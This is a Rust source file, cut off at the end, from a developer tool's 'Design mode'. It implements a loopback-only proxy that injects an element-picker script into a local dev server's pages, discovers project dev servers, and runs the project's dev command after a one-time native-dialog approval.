//! Design mode's canvas: a loopback proxy in front of a project's own dev
//! server that adds one script — the element picker — to its HTML pages.
//!
//! The canvas is an iframe, and the page in it belongs to another origin
//! (`http://localhost:5173` is not Klide), so Klide cannot read its DOM. The
//! proxy is the smallest way across: every request is forwarded unchanged to
//! the dev server, except that an HTML document gets
//! `<script src="/__klide_design/agent.js">` and loses the headers that would
//! forbid framing it. The script talks to Klide by `postMessage`, carrying a
//! per-canvas token. WebSocket upgrades (the dev server's hot reload) are
//! piped through untouched, so edits still appear live.
//!
//! Only loopback upstreams are accepted — this never proxies the internet —
//! and the listener binds 127.0.0.1 on a free port. Plain HTTP/1.1 only:
//! development servers do not need more.

use std::collections::HashMap;
use std::io::{self, Read, Write};
use std::net::{Shutdown, SocketAddr, TcpListener, TcpStream, ToSocketAddrs};
#[cfg(any(target_os = "macos", test))]
use std::path::Path;
use std::path::PathBuf;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, LazyLock, Mutex};
use std::time::Duration;

const AGENT: &str = include_str!("design_agent.js");
const AGENT_PATH: &str = "/__klide_design/agent.js";
const MAX_HEAD: usize = 64 * 1024;
const MAX_HTML: usize = 16 * 1024 * 1024;

/// Ports dev servers usually take, probed when Design mode opens.
const COMMON_PORTS: &[u16] = &[5173, 5174, 3000, 3001, 1420, 4321, 4200, 8080, 8000];

#[derive(Clone, Debug, PartialEq, Eq)]
struct Upstream {
    addr: SocketAddr,
    /// What the dev server expects in `Host` — `localhost:5173`, not our port.
    host: String,
}

struct Canvas {
    upstream: Upstream,
    port: u16,
    token: String,
    stop: Arc<AtomicBool>,
}

// A mounted view owns one token. A delayed cleanup can only close its own proxy.
static CANVASES: LazyLock<Mutex<HashMap<String, Canvas>>> = LazyLock::new(Default::default);

/// Whether this page is still being served; a picture is only taken of one that is.
pub(crate) fn has_canvas(token: &str) -> bool {
    CANVASES.lock().is_ok_and(|all| all.contains_key(token))
}

#[derive(serde::Serialize)]
#[serde(rename_all = "camelCase")]
pub struct CanvasInfo {
    /// The page to load in the iframe, through the proxy.
    url: String,
    /// Carried by every message the injected script posts.
    token: String,
    /// The proxy's origin — messages from anywhere else are ignored.
    origin: String,
}

/// Parse `http://localhost:5173/path?q` into the upstream and the path. Only
/// loopback hosts are accepted.
fn parse_url(url: &str) -> Result<(Upstream, String), String> {
    let rest = url
        .trim()
        .strip_prefix("http://")
        .ok_or("Preview opens http:// addresses only")?;
    let (authority, path) = match rest.find('/') {
        Some(i) => (&rest[..i], rest[i..].to_string()),
        None => (rest, "/".to_string()),
    };
    let (host, port) = match authority.rsplit_once(':') {
        Some((h, p)) if !h.ends_with(']') || h.starts_with('[') => {
            (h, p.parse::<u16>().map_err(|_| format!("Not a port: {p}"))?)
        }
        _ => (authority, 80),
    };
    let bare = host.trim_start_matches('[').trim_end_matches(']');
    if !matches!(bare, "localhost" | "127.0.0.1" | "::1") {
        return Err("Preview only opens servers on this machine (localhost)".into());
    }
    let addr = (
        if bare == "localhost" {
            "127.0.0.1"
        } else {
            bare
        },
        port,
    )
        .to_socket_addrs()
        .map_err(|e| e.to_string())?
        .next()
        .ok_or("Unresolvable address")?;
    Ok((
        Upstream {
            addr,
            host: authority.to_string(),
        },
        path,
    ))
}

fn token() -> String {
    let mut bytes = [0u8; 16];
    getrandom::fill(&mut bytes).expect("system randomness");
    bytes.iter().map(|b| format!("{b:02x}")).collect()
}

fn start(upstream: Upstream) -> Result<Canvas, String> {
    let listener = TcpListener::bind("127.0.0.1:0").map_err(|e| e.to_string())?;
    let port = listener.local_addr().map_err(|e| e.to_string())?.port();
    let token = token();
    let stop = Arc::new(AtomicBool::new(false));
    let (up, tok, halt) = (upstream.clone(), token.clone(), stop.clone());
    std::thread::Builder::new()
        .name("design-canvas".into())
        .spawn(move || {
            for conn in listener.incoming() {
                if halt.load(Ordering::SeqCst) {
                    break;
                }
                let Ok(client) = conn else { continue };
                let (up, tok) = (up.clone(), tok.clone());
                let _ = std::thread::Builder::new()
                    .name("design-canvas-conn".into())
                    .spawn(move || {
                        let _ = serve(client, &up, &tok);
                    });
            }
        })
        .map_err(|e| e.to_string())?;
    Ok(Canvas {
        upstream,
        port,
        token,
        stop,
    })
}

fn stop_canvas(canvas: Canvas) {
    canvas.stop.store(true, Ordering::SeqCst);
    // Wake the accept loop so it sees the flag.
    let _ = TcpStream::connect(("127.0.0.1", canvas.port));
}

/// Open (or reuse) the canvas for `url`; returns the proxied page address.
pub fn open(url: &str, previous: Option<&str>) -> Result<CanvasInfo, String> {
    let (mut upstream, path) = parse_url(url)?;
    if !reachable(upstream.addr) {
        // Vite can bind localhost exclusively on IPv6.
        upstream.addr.set_ip(std::net::Ipv6Addr::LOCALHOST.into());
        if upstream.host.split(':').next() != Some("localhost") || !reachable(upstream.addr) {
            return Err(format!("Nothing answers at {url}"));
        }
    }
    let mut canvases = CANVASES.lock().map_err(|_| "canvas lock poisoned")?;
    let c = match previous.and_then(|id| canvases.get(id)) {
        Some(c) if c.upstream == upstream => c,
        _ => {
            let new = start(upstream)?;
            canvases.entry(new.token.clone()).or_insert(new)
        }
    };
    let origin = format!("http://127.0.0.1:{}", c.port);
    Ok(CanvasInfo {
        url: format!("{origin}{path}"),
        token: c.token.clone(),
        origin,
    })
}

pub fn close(token: &str) {
    if let Some(canvas) = CANVASES.lock().ok().and_then(|mut all| all.remove(token)) {
        stop_canvas(canvas);
    }
}

fn reachable(addr: SocketAddr) -> bool {
    TcpStream::connect_timeout(&addr, Duration::from_millis(300)).is_ok()
}

#[derive(serde::Serialize, Default)]
pub struct Candidates {
    project: Vec<String>,
    other: Vec<String>,
}

/// True when `dir` is part of the project at `root`: the folder itself, or one
/// inside it that no other checkout claims. A server of a monorepo runs from
/// `apps/web`, and an agent's worktree under `.claude/worktrees` is another
/// project even though its path starts with this one.
#[cfg(any(target_os = "macos", test))]
fn belongs_to(root: &Path, dir: &Path) -> bool {
    for folder in dir.ancestors() {
        if folder == root {
            return true;
        }
        if folder.join(".git").exists() {
            return false;
        }
    }
    false
}

/// Agents work in the project folder and some of them listen there too
/// (OpenCode serves its own web page). None of them is the project's app. Claude
/// Code runs from a file named after its version, so that is its name here.
#[cfg(any(target_os = "macos", test))]
fn is_agent_process(command: &str) -> bool {
    let version = command.contains('.') && command.chars().all(|c| c == '.' || c.is_ascii_digit());
    command == "klide" || version || crate::delegate::catalog().iter().any(|d| d.binary == command)
}

/// One process as `lsof -F` prints it: `p` opens it, `c` names its command and
/// each `n` is one of its sockets or folders.
#[cfg(any(target_os = "macos", test))]
fn lsof_records(output: &str) -> Vec<(u32, String, Vec<String>)> {
    let mut found: Vec<(u32, String, Vec<String>)> = vec![];
    for line in output.lines() {
        let Some(kind) = line.chars().next() else { continue };
        let value = &line[kind.len_utf8()..];
        match (kind, found.last_mut()) {
            ('p', _) => found.extend(value.parse().ok().map(|pid| (pid, String::new(), vec![]))),
            ('c', Some(last)) => last.1 = value.to_string(),
            ('n', Some(last)) => last.2.push(value.to_string()),
            _ => {}
        }
    }
    found
}

/// A port and the process that listens on it.
type Listener = (u16, u32);

/// Ports this project's own processes listen on, whoever started them. A server
/// started outside Klide leaves no record, so it is matched by the folder it
/// runs in. Anything that cannot be matched needs an explicit choice.
#[cfg(target_os = "macos")]
fn project_listeners(workspace: &str) -> Vec<Listener> {
    let lsof = |args: &[&str]| {
        std::process::Command::new("/usr/sbin/lsof")
            .args(args)
            .output()
            .map(|out| lsof_records(&String::from_utf8_lossy(&out.stdout)))
            .unwrap_or_default()
    };
    let Ok(root) = std::fs::canonicalize(workspace) else { return vec![] };
    let mut listeners = HashMap::<u32, Vec<u16>>::new();
    for (pid, command, sockets) in lsof(&["-nP", "-iTCP", "-sTCP:LISTEN", "-Fpcn"]) {
        if pid == std::process::id() || is_agent_process(&command) {
            continue;
        }
        let ports: Vec<u16> = sockets
            .iter()
            .filter_map(|name| name.rsplit_once(':'))
            .filter(|(host, _)| matches!(*host, "127.0.0.1" | "[::1]" | "*"))
            .filter_map(|(_, port)| port.parse().ok())
            .collect();
        if !ports.is_empty() {
            listeners.insert(pid, ports);
        }
    }
    if listeners.is_empty() {
        return vec![];
    }
    let ids = listeners.keys().map(u32::to_string).collect::<Vec<_>>().join(",");
    let mut found: Vec<Listener> = lsof(&["-nP", "-a", "-p", &ids, "-d", "cwd", "-Fpn"])
        .into_iter()
        .filter(|(_, _, dirs)| dirs.iter().any(|dir| belongs_to(&root, Path::new(dir))))
        .flat_map(|(pid, _, _)| listeners.remove(&pid).unwrap_or_default().into_iter().map(move |port| (port, pid)))
        .collect();
    found.sort_unstable();
    found.dedup_by_key(|(port, _)| *port);
    found
}

#[cfg(not(target_os = "macos"))]
fn project_listeners(_: &str) -> Vec<Listener> { vec![] }

fn project_ports(workspace: &str) -> Vec<u16> {
    project_listeners(workspace).into_iter().map(|(port, _)| port).collect()
}

#[derive(Clone, Copy, PartialEq)]
enum Answer {
    Page,
    /// Perhaps the app: a 404 page at `/` is an app with a base path, or an API.
    Maybe,
    /// It took the request and has not answered, as a dev server does while it
    /// compiles the first page.
    Busy,
    No,
}

/// What a port says to `GET /`. A project also listens for debuggers, databases
/// and its own API.
fn probe(port: u16) -> Answer {
    let ask = || -> io::Result<Head> {
        let mut stream = TcpStream::connect_timeout(&([127, 0, 0, 1], port).into(), Duration::from_millis(300))
            .or_else(|_| TcpStream::connect_timeout(&(std::net::Ipv6Addr::LOCALHOST, port).into(), Duration::from_millis(300)))?;
        stream.set_read_timeout(Some(Duration::from_millis(700)))?;
        // One write: `write!` sends a piece per argument, and a server that answers
        // the first piece and hangs up looks like one that refused.
        let request = format!("GET / HTTP/1.1\r\nHost: localhost:{port}\r\nAccept: text/html\r\nConnection: close\r\n\r\n");
        stream.write_all(request.as_bytes())?;
        read_head(&mut stream).map(|(head, _)| head)
    };
    match ask() {
        Ok(head) => {
            let status = head.first.strip_prefix("HTTP/").and_then(|line| line.split_whitespace().nth(1)).unwrap_or_default();
            let html = head.get("content-type").is_some_and(|kind| kind.contains("text/html"));
            match status {
                "" => Answer::No,
                "404" if html => Answer::Maybe,
                _ if html || status.starts_with('3') => Answer::Page,
                _ => Answer::No,
            }
        }
        Err(e) if matches!(e.kind(), io::ErrorKind::WouldBlock | io::ErrorKind::TimedOut) => Answer::Busy,
        Err(_) => Answer::No,
    }
}

/// What each listener answered. The open pane looks again every few seconds, and
/// a server must not fill its log with Klide's visits: a page stays a page for
/// as long as its process lives, anything else is asked again after a minute.
static ANSWERS: LazyLock<Mutex<HashMap<Listener, (Answer, std::time::Instant)>>> = LazyLock::new(Default::default);

/// The ports that serve a page. One that may be the app counts only when no
/// other surely is.
fn page_servers(listeners: &[Listener]) -> Vec<u16> {
    let known = |listener: &Listener| {
        let answers = ANSWERS.lock().ok()?;
        let (answer, at) = answers.get(listener)?;
        (*answer == Answer::Page || at.elapsed() < Duration::from_secs(60)).then_some(*answer)
    };
    let checks: Vec<_> = listeners
        .iter()
        .map(|listener| (*listener, known(listener).ok_or(listener.0).map_err(|port| std::thread::spawn(move || probe(port)))))
        .collect();
    let (mut pages, mut maybe) = (vec![], vec![]);
    for (listener, check) in checks {
        let answer = check.unwrap_or_else(|asked| {
            let answer = asked.join().unwrap_or(Answer::No);
            if let (true, Ok(mut answers)) = (answer != Answer::Busy, ANSWERS.lock()) {
                answers.insert(listener, (answer, std::time::Instant::now()));
            }
            answer
        });
        match answer {
            Answer::Page => pages.push(listener.0),
            Answer::Maybe | Answer::Busy => maybe.push(listener.0),
            Answer::No => {}
        }
    }
    if pages.is_empty() { maybe } else { pages }
}

/// What `preview_open` tells the agent about the project's server, so it does
/// not have to guess what the pane shows.
pub(crate) fn preview_state(workspace: &str) -> String {
    if dev_status(workspace).running {
        return "The project's dev server is running from Klide.".into();
    }
    match page_servers(&project_listeners(workspace)).as_slice() {
        [] => "No dev server is running for this project yet. The pane offers the user a Run button, and shows the app by itself once a server is up.".into(),
        [port] => format!("It shows the project's server on http://localhost:{port}/."),
        ports => format!("Several of the project's servers are running (ports {}), each on its own tab. Pass url to choose one.",
            ports.iter().map(u16::to_string).collect::<Vec<_>>().join(", ")),
    }
}

/// An agent may name only a server of its own project. The address field stays
/// free, for containers and forwarded ports.
pub(crate) fn preview_target(workspace: &str, requested: Option<&str>) -> Result<Option<String>, String> {
    let Some(raw) = requested else { return Ok(None) };
    let raw = raw.trim();
    if raw.is_empty() || raw.len() > 4096 || raw.chars().any(char::is_control) {
        return Err("url must be a local HTTP address. Leave it out to show the project's server.".into());
    }
    let url = if raw.contains("://") { raw.to_owned() } else { format!("http://{raw}") };
    let (upstream, _) = parse_url(&url)?;
    let managed = dev_status(workspace);
    let managed_port = managed.url.as_deref().and_then(|u| parse_url(u).ok()).map(|(up, _)| up.addr.port());
    let port = upstream.addr.port();
    if !(managed.running && managed_port == Some(port)) && !project_ports(workspace).contains(&port) {
        return Err("No server of this project listens there. Leave url out to show the project's server, or ask the user to type the address.".into());
    }
    Ok(Some(url))
}

fn candidates(workspace: &str) -> Candidates {
    let address = |port: &u16| format!("http://localhost:{port}/");
    let mine = project_listeners(workspace);
    let other = COMMON_PORTS.iter().filter(|port| !mine.iter().any(|(own, _)| own == *port)).filter(|port| {
        reachable(([127, 0, 0, 1], **port).into()) || reachable((std::net::Ipv6Addr::LOCALHOST, **port).into())
    });
    Candidates {
        other: other.map(address).collect(),
        project: page_servers(&mine).iter().map(address).collect(),
    }
}

// ── HTTP ────────────────────────────────────────────────────────────────────

struct Head {
    first: String,
    headers: Vec<(String, String)>,
}

impl Head {
    fn get(&self, name: &str) -> Option<&str> {
        self.headers
            .iter()
            .find(|(k, _)| k.eq_ignore_ascii_case(name))
            .map(|(_, v)| v.as_str())
    }
    fn without(mut self, names: &[&str]) -> Self {
        self.headers
            .retain(|(k, _)| !names.iter().any(|n| k.eq_ignore_ascii_case(n)));
        self
    }
    fn with(mut self, name: &str, value: &str) -> Self {
        self.headers.push((name.into(), value.into()));
        self
    }
    fn bytes(&self) -> Vec<u8> {
        let mut out = format!("{}\r\n", self.first);
        for (k, v) in &self.headers {
            out.push_str(&format!("{k}: {v}\r\n"));
        }
        out.push_str("\r\n");
        out.into_bytes()
    }
}

/// Read up to the blank line. Returns the parsed head and any body bytes that
/// arrived in the same reads.
fn read_head(stream: &mut TcpStream) -> io::Result<(Head, Vec<u8>)> {
    let mut buf = Vec::with_capacity(4096);
    let mut chunk = [0u8; 4096];
    loop {
        if let Some(end) = buf.windows(4).position(|w| w == b"\r\n\r\n") {
            let text = String::from_utf8_lossy(&buf[..end]).to_string();
            let mut lines = text.split("\r\n");
            let first = lines.next().unwrap_or_default().to_string();
            let headers = lines
                .filter_map(|l| l.split_once(':'))
                .map(|(k, v)| (k.trim().to_string(), v.trim().to_string()))
                .collect();
            return Ok((Head { first, headers }, buf[end + 4..].to_vec()));
        }
        if buf.len() > MAX_HEAD {
            return Err(io::Error::new(
                io::ErrorKind::InvalidData,
                "header too large",
            ));
        }
        let n = stream.read(&mut chunk)?;
        if n == 0 {
            return Err(io::ErrorKind::UnexpectedEof.into());
        }
        buf.extend_from_slice(&chunk[..n]);
    }
}

fn respond(client: &mut TcpStream, status: &str, kind: &str, body: &[u8]) -> io::Result<()> {
    let head = format!(
        "HTTP/1.1 {status}\r\nContent-Type: {kind}\r\nContent-Length: {}\r\nCache-Control: no-store\r\nConnection: close\r\n\r\n",
        body.len()
    );
    client.write_all(head.as_bytes())?;
    client.write_all(body)
}

fn pipe(mut from: TcpStream, mut to: TcpStream) {
    let _ = io::copy(&mut from, &mut to);
    let _ = to.shutdown(Shutdown::Write);
}

fn serve(mut client: TcpStream, up: &Upstream, token: &str) -> io::Result<()> {
    client.set_read_timeout(Some(Duration::from_secs(30)))?;
    let (req, early) = read_head(&mut client)?;
    let expected_host = format!("127.0.0.1:{}", client.local_addr()?.port());
    if req.get("host") != Some(expected_host.as_str()) {
        return respond(&mut client, "403 Forbidden", "text/plain", b"Invalid canvas host");
    }
    let target = req.first.split(' ').nth(1).unwrap_or("/").to_string();
    if target.split('?').next() == Some(AGENT_PATH) {
        let script = AGENT.replace("__KLIDE_TOKEN__", token);
        return respond(
            &mut client,
            "200 OK",
            "text/javascript; charset=utf-8",
            script.as_bytes(),
        );
    }
    let upgrade = req.get("upgrade").is_some();
    let mut server = TcpStream::connect_timeout(&up.addr, Duration::from_secs(5))?;
    let req = req
        .without(&[
            "host",
            "accept-encoding",
            "connection",
            "keep-alive",
            "proxy-connection",
        ])
        .with("Host", &up.host)
        .with("Accept-Encoding", "identity")
        .with("Connection", if upgrade { "Upgrade" } else { "close" });
    server.write_all(&req.bytes())?;
    server.write_all(&early)?;

    if upgrade {
        // Hot reload: from here on it is the dev server's own protocol.
        client.set_read_timeout(None)?;
        let (c2, s2) = (client.try_clone()?, server.try_clone()?);
        std::thread::spawn(move || pipe(c2, s2));
        pipe(server, client);
        return Ok(());
    }

    // Request body: dev traffic is mostly GET; forward a declared length.
    let declared: usize = req
        .get("content-length")
        .and_then(|v| v.parse().ok())
        .unwrap_or(0);
    if declared > early.len() {
        let mut body = (&mut client).take((declared - early.len()) as u64);
        io::copy(&mut body, &mut server)?;
    }

    server.set_read_timeout(Some(Duration::from_secs(60)))?;
    let (res, start) = read_head(&mut server)?;
    let html = res
        .get("content-type")
        .is_some_and(|t| t.to_ascii_lowercase().starts_with("text/html"));
    let ok = res.first.split(' ').nth(1) == Some("200");
    if !(html && ok) {
        let res = res
            .without(&["connection", "keep-alive"])
            .with("Connection", "close");
        client.write_all(&res.bytes())?;
        client.write_all(&start)?;
        io::copy(&mut server, &mut client)?;
        return Ok(());
    }
    // An HTML page: we asked for `Connection: close`, so the body ends at EOF.
    let mut body = start;
    (&mut server).take(MAX_HTML as u64).read_to_end(&mut body)?;
    if res
        .get("transfer-encoding")
        .is_some_and(|t| t.eq_ignore_ascii_case("chunked"))
    {
        body = dechunk(&body);
    }
    let body = inject(&body);
    let res = res
        .without(&[
            "content-length",
            "transfer-encoding",
            "content-encoding",
            "connection",
            "keep-alive",
            "content-security-policy",
            "x-frame-options",
            "etag",
        ])
        .with("Content-Length", &body.len().to_string())
        .with("Cache-Control", "no-store")
        .with("Connection", "close");
    client.write_all(&res.bytes())?;
    client.write_all(&body)
}

fn dechunk(raw: &[u8]) -> Vec<u8> {
    let mut out = Vec::with_capacity(raw.len());
    let mut i = 0;
    while let Some(eol) = raw[i..].windows(2).position(|w| w == b"\r\n") {
        let size_line = String::from_utf8_lossy(&raw[i..i + eol]).to_string();
        let size = usize::from_str_radix(size_line.split(';').next().unwrap_or("0").trim(), 16)
            .unwrap_or(0);
        i += eol + 2;
        if size == 0 || i + size > raw.len() {
            break;
        }
        out.extend_from_slice(&raw[i..i + size]);
        i += size + 2;
    }
    out
}

/// Put the picker script first in `<head>`, or first in the document.
fn inject(html: &[u8]) -> Vec<u8> {
    let tag = format!("<script src=\"{AGENT_PATH}\"></script>");
    let lower = html.to_ascii_lowercase();
    let at = lower
        .windows(5)
        .position(|w| w == b"<head")
        .and_then(|h| {
            lower[h..]
                .iter()
                .position(|b| *b == b'>')
                .map(|g| h + g + 1)
        })
        .unwrap_or(0);
    let mut out = Vec::with_capacity(html.len() + tag.len());
    out.extend_from_slice(&html[..at]);
    out.extend_from_slice(tag.as_bytes());
    out.extend_from_slice(&html[at..]);
    out
}

// ── the project's dev server, started from Design mode ──────────────────────
//
// "Run" in an empty canvas starts the project's own dev script (the renderer
// reads package.json and sends the exact command it shows the user). It runs
// in the user's login shell — a Finder-launched app has a minimal PATH, and
// node often comes from nvm in the shell's rc — in its own process group, so
// Stop and app exit take the whole tree down. Output is kept as a short tail
// and scanned for the first local address the server prints.

struct DevServer {
    child: std::process::Child,
    command: String,
    tail: Arc<Mutex<String>>,
    url: Arc<Mutex<Option<String>>>,
}

// Managed servers survive tab switches. Worktrees have distinct canonical paths.
static SERVERS: LazyLock<Mutex<HashMap<PathBuf, DevServer>>> = LazyLock::new(Default::default);
fn workspace_key(workspace: &str) -> PathBuf {
    std::fs::canonicalize(workspace).unwrap_or_else(|_| PathBuf::from(workspace))
}
const TAIL: usize = 8 * 1024;

#[derive(serde::Serialize, Default)]
#[serde(rename_all = "camelCase")]
pub struct DevStatus {
    running: bool,
    command: Option<String>,
    /// The first local address the server printed.
    url: Option<String>,
    /// The end of its output, ANSI codes removed.
    tail: String,
    exit_code: Option<i32>,
}

fn strip_ansi(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut chars = text.chars().peekable();
    while let Some(c) = chars.next() {
        if c == '\u{1b}' {
            if chars.peek() == Some(&'[') {
                chars.next();
                for n in chars.by_ref() {
                    if n.is_ascii_alphabetic() {
                        break;
                    }
                }
            }
            continue;
        }
        out.push(c);
    }
    out
}

/// The first `http://localhost:PORT/...` or `http://127.0.0.1:PORT/...` in a line.
fn local_url(line: &str) -> Option<String> {
    for host in ["http://localhost:", "http://127.0.0.1:", "http://[::1]:"] {
        if let Some(at) = line.find(host) {
            let rest = &line[at..];
            let end = rest
                .find(|c: char| c.is_whitespace() || c == '"' || c == '\'' || c == ')')
                .unwrap_or(rest.len());
            let url = rest[..end].trim_end_matches(['.', ',']);
            if url.len() > host.len() && url[host.len()..].starts_with(|c: char| c.is_ascii_digit())
            {
                return Some(url.to_string());
            }
        }
    }
    None
}

fn kill_group(child: &mut std::process::Child) {
    #[cfg(unix)]
    unsafe {
        libc::kill(-(child.id() as i32), libc::SIGTERM);
    }
    #[cfg(not(unix))]
    let _ = child.kill();
    let deadline = std::time::Instant::now() + Duration::from_secs(3);
    while std::time::Instant::now() < deadline {
        if matches!(child.try_wait(), Ok(Some(_))) {
            return;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
    #[cfg(unix)]
    unsafe {
        libc::kill(-(child.id() as i32), libc::SIGKILL);
    }
    let _ = child.kill();
    let _ = child.wait();
}

pub fn run_dev(workspace: &str, command: &str) -> Result<(), String> {
    let dir = std::path::Path::new(workspace);
    if !dir.is_dir() {
        return Err("The project folder is not available".into());
    }
    let command = validate_dev_command(command)?;
    let key = workspace_key(workspace);
    let mut servers = SERVERS.lock().map_err(|_| "dev lock poisoned")?;
    if let Some(dev) = servers.get_mut(&key) {
        if dev.child.try_wait().map_err(|e| e.to_string())?.is_none() {
            return Err("A dev server is already running for this folder.".into());
        }
    }
    let shell = std::env::var("SHELL")
        .ok()
        .filter(|s| !s.is_empty())
        .unwrap_or_else(|| "/bin/zsh".into());
    let mut cmd = std::process::Command::new(&shell);
    cmd.args(["-l", "-i", "-c", command])
        .current_dir(dir)
        .env("FORCE_COLOR", "0")
        .env("BROWSER", "none") // don't open a browser tab; the canvas is the browser
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped());
    #[cfg(unix)]
    {
        use std::os::unix::process::CommandExt;
        cmd.process_group(0);
    }
    let mut child = cmd
        .spawn()
        .map_err(|e| format!("Could not start {command}: {e}"))?;
    let tail = Arc::new(Mutex::new(String::new()));
    let url = Arc::new(Mutex::new(None));
    for stream in [
        child
            .stdout
            .take()
            .map(|s| Box::new(s) as Box<dyn Read + Send>),
        child
            .stderr
            .take()
            .map(|s| Box::new(s) as Box<dyn Read + Send>),
    ]
    .into_iter()
    .flatten()
    {
        let (tail, url) = (tail.clone(), url.clone());
        std::thread::spawn(move || {
            let mut reader = io::BufReader::new(stream);
            let mut line = String::new();
            while io::BufRead::read_line(&mut reader, &mut line)
                .map(|n| n > 0)
                .unwrap_or(false)
            {
                let clean = strip_ansi(&line);
                if let Ok(mut u) = url.lock() {
                    if u.is_none() {
                        *u = local_url(&clean);
                    }
                }
                if let Ok(mut t) = tail.lock() {
                    t.push_str(&clean);
                    if t.len() > TAIL {
                        let cut = t.len() - TAIL;
                        let cut = (cut..t.len())
                            .find(|i| t.is_char_boundary(*i))
                            .unwrap_or(t.len());
                        t.drain(..cut);
                    }
                }
                line.clear();
            }
        });
    }
    servers.insert(key, DevServer {
        child,
        command: command.to_string(),
        tail,
        url,
    });
    Ok(())
}

pub fn dev_status(workspace: &str) -> DevStatus {
    let Ok(mut slot) = SERVERS.lock() else {
        return DevStatus::default();
    };
    let Some(dev) = slot.get_mut(&workspace_key(workspace)) else {
        return DevStatus::default();
    };
    let exit = dev.child.try_wait().ok().flatten();
    DevStatus {
        running: exit.is_none(),
        command: Some(dev.command.clone()),
        url: dev.url.lock().ok().and_then(|u| u.clone()),
        tail: dev.tail.lock().map(|t| t.clone()).unwrap_or_default(),
        exit_code: exit.and_then(|s| s.code()),
    }
}

fn stop_workspace(workspace: &str) {
    let taken = SERVERS.lock().ok().and_then(|mut all| all.remove(&workspace_key(workspace)));
    if let Some(mut dev) = taken {
        if !matches!(dev.child.try_wait(), Ok(Some(_))) { kill_group(&mut dev.child); }
    }
}

/// App exit only. A panel must never stop another worktree's server.
pub fn stop_dev() {
    if let Ok(mut servers) = SERVERS.lock() {
        for (_, mut dev) in servers.drain() {
            if !matches!(dev.child.try_wait(), Ok(Some(_))) { kill_group(&mut dev.child); }
        }
    }
}

// ── commands ────────────────────────────────────────────────────────────────

#[tauri::command]
pub async fn design_canvas_open(url: String, previous: Option<String>) -> Result<CanvasInfo, String> {
    crate::blocking::run(move || open(&url, previous.as_deref())).await
}

// Probe the existing upstream only. No HTTP request or page reload.
fn canvas_alive(token: &str) -> bool {
    let addr = CANVASES.lock().ok().and_then(|all| all.get(token).map(|c| c.upstream.addr));
    addr.is_some_and(reachable)
}

#[tauri::command]
pub async fn design_canvas_alive(token: String) -> Result<bool, String> {
    crate::blocking::run(move || Ok(canvas_alive(&token))).await
}

#[tauri::command]
pub async fn design_canvas_close(token: String) -> Result<(), String> {
    crate::blocking::run(move || {
        close(&token);
        Ok(())
    })
    .await
}

#[tauri::command]
pub async fn design_canvas_candidates(workspace: String) -> Result<Candidates, String> {
    crate::blocking::run(move || Ok(candidates(&workspace))).await
}

/// A dev command as the renderer sent it, trimmed — or refused before any
/// shell or dialog sees it.
fn validate_dev_command(command: &str) -> Result<&str, String> {
    let command = command.trim();
    if command.is_empty() || command.len() > 300 || command.contains('\n') {
        return Err("Not a dev command".into());
    }
    Ok(command)
}

// ── dev-command approvals ───────────────────────────────────────────────────
//
// The webview names both the folder and the command `design_dev_run` starts in
// a login shell, so a compromised renderer could run anything through it. A
// person confirms each (project, command) pair once in a native dialog; the
// approval is the sha256 of the canonical root and the exact command, kept in
// `~/.klide/design-dev-approvals.json` — never in the project, never settable
// from the webview. A changed command, or the same command in another folder,
// asks again.

/// How many approved pairs are remembered; the oldest falls off first.
const MAX_DEV_APPROVALS: usize = 200;

#[derive(serde::Serialize, serde::Deserialize, Default)]
struct DevApprovals {
    #[serde(default)]
    digests: Vec<String>,
}

fn dev_approvals_path() -> Option<std::path::PathBuf> {
    crate::delegate::home_dir(&crate::delegate::ProcessEnv)
        .map(|home| home.join(".klide/design-dev-approvals.json"))
}

fn dev_approval_digest(root: &std::path::Path, command: &str) -> String {
    use sha2::{Digest, Sha256};
    let root = root.canonicalize().unwrap_or_else(|_| root.to_path_buf());
    let mut hasher = Sha256::new();
    hasher.update(root.to_string_lossy().as_bytes());
    hasher.update([0u8]);
    hasher.update(command.as_bytes());
    hasher.finalize().iter().map(|b| format!("{b:02x}")).collect()
}

/// The approved digests in `store`. A missing or unreadable file approves
/// nothing: broken storage never skips the dialog.
fn read_dev_approvals(store: &std::path::Path) -> Vec<String> {
    std::fs::read(store)
        .ok()
        .and_then(|bytes| serde_json::from_slice::<DevApprovals>(&bytes).ok())
        .map(|approved| approved.digests)
        .unwrap_or_default()
}

fn dev_command_is_approved(store: &std::path::Path, root: &std::path::Path, command: &str) -> bool {
    let digest = dev_approval_digest(root, command);
    read_dev_approvals(store).iter().any(|known| *known == digest)
}

fn approve_dev_command(store: &std::path::Path, root: &std::path::Path, command: &str) -> Result<(), String> {
    let digest = dev_approval_digest(root, command);
    let mut digests = read_dev_approvals(store);
    digests.retain(|known| *known != digest);
    digests.push(digest);
    if digests.len() > MAX_DEV_APPROVALS {
        digests.drain(..digests.len() - MAX_DEV_APPROVALS);
    }
    let text = serde_json::to_string_pretty(&DevApprovals { digests }).map_err(|e| e.to_string())?;
    crate::agent::approval_store::write_private(store, format!("{text}\n").as_bytes())
}

/// Start the project's dev command. Only a click reaches this: an agent can open
/// the pane, never press Run. The first launch of a command also asks in a macOS
/// dialog the web view cannot draw or answer. `false`: the user said no.
#[tauri::command]
pub async fn design_dev_run(window: tauri::Window, workspace: String, command: String) -> Result<bool, String> {
    use tauri_plugin_dialog::{DialogExt, MessageDialogButtons, MessageDialogKind};

    let command = validate_dev_command(&command)?.to_string();
    let store = dev_approvals_path().ok_or("No home folder to keep dev-command approvals in")?;
    let root = PathBuf::from(&workspace);
    let known = {
        let (store, root, command) = (store.clone(), root.clone(), command.clone());
        crate::blocking::run(move || Ok(dev_command_is_approved(&store, &root, &command))).await?
    };
    if !known {
        let prompt = format!(
            "{command}\n\nKlide runs it in {workspace}. It remembers your answer for this project \
             and asks again if the command changes."
        );
        let approved = crate::blocking::run(move || {
            Ok(window
                .dialog()
                .message(prompt)
                .parent(&window)
                .title("Run this project's dev server?")
                .kind(MessageDialogKind::Info)
                .buttons(MessageDialogButtons::OkCancelCustom("Run".into(), "Cancel".into()))
                .blocking_show())
        })
        .await?;
        if !approved {
            return Ok(false);
        }
        let (store, root, command) = (store.clone(), root.clone(), command.clone());
        crate::blocking::run(move || approve_dev_command(&store, &root, &command)).await?;
    }
    crate::blocking::run(move || run_dev(&workspace, &command)).await?;
    Ok(true)
}

#[tauri::command]
pub async fn design_dev_status(workspace: String) -> Result<DevStatus, String> {
